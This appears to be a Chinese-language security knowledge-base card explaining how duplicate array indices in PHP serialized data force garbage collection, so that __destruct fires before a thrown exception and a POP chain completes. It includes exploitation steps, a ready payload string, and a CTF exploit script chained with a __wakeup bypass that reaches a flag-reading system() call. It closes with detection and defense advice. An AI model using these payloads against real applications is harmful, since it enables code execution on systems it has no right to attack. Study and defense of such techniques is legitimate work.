---
id: web-php-deserialization-duplicate-array-index-forced-gc-destruct
title: PHP 反序列化后 throw 阻断析构：利用序列化数组重复索引与 GC 根缓冲强制垃圾回收，在异常终止前触发 __destruct 续接 POP 链
type: scenario
domain: web
path: web/php/deserialization
technique: php-unserialize-duplicate-index-forced-gc-destruct
aliases:
- 强制触发垃圾回收
- PHP GC 反序列化
- 重复索引触发 destruct
- unserialize 强制 GC
- throw Exception 拦截析构绕过
- gc_root_buffer 反序列化
tags:
- php
- deserialization
- pop-chain
- garbage-collection
- destruct
- gc
- refcount
- unserialize
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T02:09:07+08:00'
  notes: 已对照原文全文核对（meta images=0，文中3张图为 gitee 外链未随文抓取）：重复索引触发 zend_hash_update 释放旧 zval→gc_zval_possible_root→gc_root_buffer 满 10000→gc_collect_cycles 的机制与原文一致；GC_ROOT_BUFFER_MAX_ENTRIES=10000、var_hash 导致 refcount 偏高、ArrayObject 两次/三次递减法的描述均与原文相符；CTF 链 B::__destruct→A::__get→Fun::__call→call_user_func(Test::getFlag) 与原文 exp/payload 一致；最小 payload a:2:{i:0;O:1:B...i:0;i:0;} 与原文示例对应。dedup top 为 premature-destruct-bypass（其变体二仅一句重复键覆盖）等 related 不同侧重，本卡为强制 GC 机制完整场景，不重复。未验证点：未本机复跑（原文成功截图在 gitee 外链）；confidence medium 合理；frontmatter 无 sources/source_url。
---

## 一句话结论

当反序列化入口在 `unserialize()` 之后立刻 `throw new Exception(...)`（或业务异常提前终止请求）导致对象析构被推迟/阻断时，可以在同一份序列化数据里构造**重复的数组索引**（如 `a:2:{i:0;O:1:"B":0:{}i:0;i:0;}`）或大量数组元素：反序列化过程中重复 key 触发 `zend_hash_update` 释放旧 zval，zval 销毁把潜在循环引用加入 GC 根缓冲，缓冲满（默认 10000 个根）即触发 `gc_collect_cycles()`，在异常终止前强制回收并调用 `__destruct`，让原本走不到的 POP 链继续执行。

## 原理

- **析构时机**：`__destruct` 在对象引用计数归零或脚本正常结束释放内存时调用；若 `unserialize` 后抛出未捕获异常/提前 `exit`，对象可能仍被符号表引用，正常析构被延后或跳过，依赖 `__destruct` 的 POP 链就断了。
- **旧/新 GC**：PHP 5.3 起使用「引用计数 + 循环引用检测」：每个 zval 有 `refcount` 与 `is_ref`；循环引用使 refcount 永不归零，需要 GC 检测。zval 销毁时 `gc_zval_possible_root()` 把可能的根（数组/对象）放入 `gc_root_buffer`；`gc_collect_cycles()` 在手动调用或根缓冲满（`GC_ROOT_BUFFER_MAX_ENTRIES=10000`）时执行，标记并回收循环垃圾，回收时调用对象析构。
- **反序列化为什么能填满根缓冲**：序列化格式允许同一个数组索引出现多次（`i:0` 重复）；反序列化在 `zend_hash_update` 时若 key 已存在，会释放旧元素 zval，旧 zval 若是对象/数组即进入 GC 候选根。不断重复索引/插入大量元素即可把根缓冲推向 10000，触发一次 GC。
- **refcount 偏高的修正**：反序列化期间 `var_hash` 会为后续引用解析保留引用，使元素 refcount 比完成时多；要清零目标 zval 的引用需要额外减引用。已知方法是用 `ArrayObject` 的反序列化初始化引用另一数组，制造两次访问，再用第二个 `ArrayObject` 第三次递减（evonide 的「Breaking PHP's Garbage Collection and Unserialize」）。CTF 场景通常只需重复索引 + 多份对象/空格填充即可观察到析构被触发。
- **为什么成立**：GC 的触发条件由攻击者可控的序列化数据元素数量/重复 key 决定，而 GC 回收会真实调用 `__destruct`；因此把「希望析构发生的对象」放进被重复索引引用的数组里，就能在异常抛出前完成一次回收。

## 触发条件

- 存在 `unserialize()` 入口，且其后有异常/`exit`/`die` 等提前终止，使正常脚本结束时的析构不可依赖（如原文 `unserialize($_GET['pop']); throw new Exception("no pop");`）；
- PHP 5.3+（引入循环 GC）；目标未禁用/干扰 GC（`zend.enable_gc=On`，默认）；
- 序列化数据可包含任意数组结构（入口未使用 `allowed_classes` 白名单/签名校验）；
- 目标 POP 链依赖 `__destruct` 起点，且该对象能被放入数组元素。

## 利用步骤

1. 按正常 POP 链构造对象图，确认链的起点是 `__destruct`（如原文 `B::__destruct` 触发 `A::__get → Fun::__call → Test::getFlag`）。
2. 把起点对象放入数组并序列化，例如 `serialize([new B, new B])` 得到 `a:2:{i:0;O:1:"B":0:{}i:1;O:1:"B":0:{}}`。
3. 把第二个元素的索引改成第一个元素的索引，形成重复 key：`a:2:{i:0;O:1:"B":0:{}i:0;i:0;}`；可复制多份/在重复项之间加空格（`i:0;...i:0;...` 用空白分隔）增加触发次数。
4. 若链中还有 `__wakeup` 拦截（如原文 `Fun::__wakeup` 置空 `func` 并 `die`），同时用属性个数不匹配绕过（把 `O:3:"Fun":1:` 改为 `O:3:"Fun":2:`，见关联卡）。
5. 提交到入口；`unserialize` 内的重复索引触发 GC，在 `throw Exception` 之前调用 `__destruct`，POP 链执行命令/读 flag。

## PoC

最简验证（无异常时正常析构也会触发，异常场景才需要 GC）：

```php
<?php
class B { function __destruct(){ echo "destruct called\n"; } }
echo serialize([new B, new B]);
// a:2:{i:0;O:1:"B":0:{}i:1;O:1:"B":0:{}}
// 改成重复索引：a:2:{i:0;O:1:"B":0:{}i:0;i:0;}
```

原文 CTF 链（`throw new Exception` 后的强制 GC；`Fun::__wakeup` 用属性个数 1→2 绕过）：

```php
<?php
class B { public $p; function __construct(){ $this->a = new A(); } }
class A { public $a; function __construct(){ $this->a = new Fun(); } }
class Fun {
    private $func = 'call_user_func_array';
    function __construct(){ $this->func = "Test::getFlag"; }
}
$o = array(new B, new B);
$a = serialize($o);                       // a:2:{i:0;O:1:"B":...i:1;O:1:"B":...}
// 重复第一个索引并留空格增加触发：
$tmp = "i:0;".serialize(new B);
$z = str_replace($tmp, $tmp." ", $a);
// 绕过 Fun::__wakeup 的属性个数：
echo urlencode(str_replace('O:3:"Fun":1:', 'O:3:"Fun":2:', $z));
```

对象图：`B::__destruct` 读取不存在的属性触发 `A::__get('')` → `$this->a->$p()` 调 `Fun::__call('')` → `call_user_func([Test,'getFlag'], '', [])` → `Test::getFlag()` 执行 `system("cat /flag?")`（原文复现时改为包含 flag 文件）。`A::__get` 的 `preg_match("/Test/", get_class($this->a))` 用于阻止直接把 `Test` 放进链，`Fun` 作为中间层绕过。

理论化的 ArrayObject 三递减方法（任意 zval refcount 清零）：反序列化一个含多处 `&X` 引用的数组 Y，用 `ArrayObject` 以 Y 初始化（GC 标记访问一次），再创建第二个 `ArrayObject`（第三次递减），把目标 zval 的 refcount 降到 0 以便回收——原文引用了该思路但未在本题中需要。

## 变体与关联

- **`__wakeup` 属性个数绕过**：原文同时使用属性计数不匹配绕过 `Fun::__wakeup`，通用原理见 [[web-php-deserialization-wakeup-property-count-bypass]]（PHP <5.6.25 / <7.0.10 的 CVE-2016-7124）。
- **引用计数/GC 相关反序列化技巧**：`R:` 引用写回对冲 `__wakeup` 清空见 [[web-php-deserialization-laravel54-pendingbroadcast-faker-wakeup-reference-bypass]]；提前析构绕过见 [[web-php-deserialization-premature-destruct-bypass]]。
- **变体**：重复索引可换成大量键值对/嵌套数组制造 GC 根；若 PHP 版本修复了重复 key 行为，可改用 ArrayObject 引用递减法。

## 检测与防御

- 禁止对不可信输入 `unserialize`；使用 `allowed_classes` 白名单与数据签名（HMAC）限制可反序列化类与结构；
- 不要在 `unserialize` 后依赖「异常/退出阻断析构」作为安全手段——攻击者可用 GC 强制回收；敏感逻辑不应放在 `__destruct`；
- 升级 PHP 到修复版本（重复 key/属性计数问题），启用 `zend.enable_gc` 正常行为并监控异常大的序列化输入；
- WAF 检测序列化串中的重复数组索引（同一 `i:N;` 出现多次）、远超正常长度的 `a:` 数组与 `O:` 对象嵌套。
